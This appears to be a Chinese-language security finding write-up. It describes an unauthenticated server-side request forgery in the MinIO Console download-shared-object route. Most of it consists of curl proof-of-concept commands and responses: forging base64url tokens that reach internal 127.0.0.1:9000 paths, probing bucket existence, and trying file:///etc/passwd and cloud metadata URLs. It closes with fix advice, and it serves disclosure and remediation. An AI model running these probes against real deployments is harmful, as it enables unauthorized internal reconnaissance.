# MinIO Console /api/v1/download-shared-object：未鉴权服务端取回 + 内部 127.0.0.1:9000 响应体透传

来源：task#250 / finding_id=3883（verified / confirmed / high）

## 0. 路由来源（非猜测）

Console 主 bundle 静态可见，且该调用**没有** `secure:!0`（设计上就是匿名分享下载口）：

```js
this.downloadSharedObject = {
  downloadSharedObject: function (t) {
    return e.request({ path: `/download-shared-object/${encodeURIComponent(t)}`, method: "GET" })
  }
}
```

```bash
curl -sk --noproxy '*' "https://<console-host>/static/js/main.<hash>.js" -o main.js
grep -o 'download-shared-object[^`"]*' main.js
```

## 1. 前置

- 目标为 MinIO Console（`/api/v1/*` REST 面；9001 直连或 nginx 443 反代皆可）
- 零 Cookie / 零 Authorization / 零账号
- 执行机 `curl -sk --noproxy '*'` 直连；只读 GET、串行 ≥2s、零写入
- 后端 S3 与 Console 同机回环（本例 127.0.0.1:9000）

## 2. 三态基线（必做，否则 200/403/500 无法判读）

```bash
H='https://<console-host>'
curl -sk --noproxy '*' -o /dev/null -w 'session %{http_code} %{size_download}B\n' "$H/api/v1/session"
# 403 65B {"detailedMessage":"Access Denied.","message":"invalid session"}
curl -sk --noproxy '*' -o /dev/null -w 'configs %{http_code} %{size_download}B\n' "$H/api/v1/configs"
# 403 63B {"detailedMessage":"Access Denied.","message":"access denied"}
curl -sk --noproxy '*' -o /dev/null -w 'noroute %{http_code} %{size_download}B\n' "$H/api/v1/zz-nonexist"
# 404 78B {"code":404,"message":"path ... was not found"}
curl -sk --noproxy '*' -w '\n[%{http_code} %{size_download}B]\n' \
  "$H/api/v1/download-shared-object/artxprobe"
# 500 105B {"detailedMessage":"illegal base64 data at input byte 8","message":"an error occurred, please try again"}
```

判据：同一前缀的业务路由都被 403 拦住，而该路由在无凭据下走到了参数解析（base64 解码失败），
说明 **handler 已进入、鉴权中间件未挂在该路由上**。

## 3. 服务端取回成立（决定性）

token = base64url(URL)，无填充：

```bash
TOK=$(printf '%s' 'http://127.0.0.1:9000/minio/health/live' | base64 -w0 | tr '+/' '-_' | tr -d '=')
curl -sk --noproxy '*' -D hdr.txt -o body.bin \
  -w '\n[%{http_code} %{size_download}B]\n' "$H/api/v1/download-shared-object/$TOK"
```

命中形态：

```text
HTTP 200 | 0B | content-length: 0
content-disposition: attachment; filename="health%2Flive"
```

连续 3 次完全一致 → 不是偶发/缓存。换 `/minio/health/cluster` 同样 200。

**响应体透传（区分内部上游 vs Console 自身错误）：**

```bash
TOK=$(printf '%s' 'http://127.0.0.1:9000/<bucket-name>' | base64 -w0 | tr '+/' '-_' | tr -d '=')
curl -sk --noproxy '*' -D hdr.txt "$H/api/v1/download-shared-object/$TOK"
```

```text
HTTP 403 | 14B | content-type: text/plain; charset=utf-8
403 Forbidden
```

Console 自己的错误体是 83B JSON；14B 纯文本是 **内部 MinIO 的原始响应体被原样转发**。
`/minio/admin/v3/info`、任意不存在的 health 路径同样回 403/14B → 可作内部路径/桶存在性探针。

## 4. 边界（影响上限，别夸大）

以下目标全部回 `403 / 83B` Console JSON
`{"detailedMessage":"403 Forbidden","message":"an error occurred, please try again"}`：

- `http://127.0.0.1:9001/`、`:19000/`、`:19001/`、`:9002/`、`:1/`
- `http://localhost:9000/...`（host 字面量限定 127.0.0.1）
- `http://example.com/`
- `http://169.254.169.254/latest/meta-data/`、`http://100.100.100.200/latest/meta-data/`（云元数据被拒）

协议层报错证明服务端确实在解析 URL：

| token | 状态码/回显 |
|---|---|
| `file:///etc/passwd` | 500 `scheme appears with empty host` |
| base64url(`{"bucket":"x"}`) | 500 `parse "...": first path segment in URL cannot contain colon` |
| base64url(`bucket/obj.txt`) | 500 `unexpected scheme found` |

结论：可触达并区分内部 127.0.0.1:9000 上的多条路径（health 200 / 任意桶 403），
可推断 S3 端点在 9000 而非 9001/19000；**未取得对象数据、未取得凭据、不能打云元数据** ⇒ high 而非 critical。

## 5. 常见假阴性 / 坑

| 现象 | 原因 |
|---|---|
| 500 `illegal base64 data at input byte N` | token 不是合法 base64url：需 `tr '+/' '-_'` 且删掉 `=` 与换行 |
| 403 / 83B JSON | 目标 host 被白名单拒绝（只认 127.0.0.1），不是路由不存在 |
| 404 | 路由不在该构建上，或反代前缀不同 |
| 走代理后 200 但无 content-disposition | 代理改写/命中缓存 → 必须 `--noproxy '*'` 复测 |
| 200 且 body 非空但非预期 | 命中的是其它上游服务；先做 4 的边界矩阵确认 host 语义 |

## 6. 取证与修复

- 证据：三态基线 + 3 次一致的 200/0B + 14B 内部原始响应 + host 边界矩阵 + 协议错误族。
- 修复：该路由按「匿名分享」设计但不应接受任意 URL——改为只接受对象 key 并在服务端拼固定上游；
  或对 token 做 host 白名单 + 仅允许本实例 bucket；同时把该路由纳入统一鉴权/审计中间件。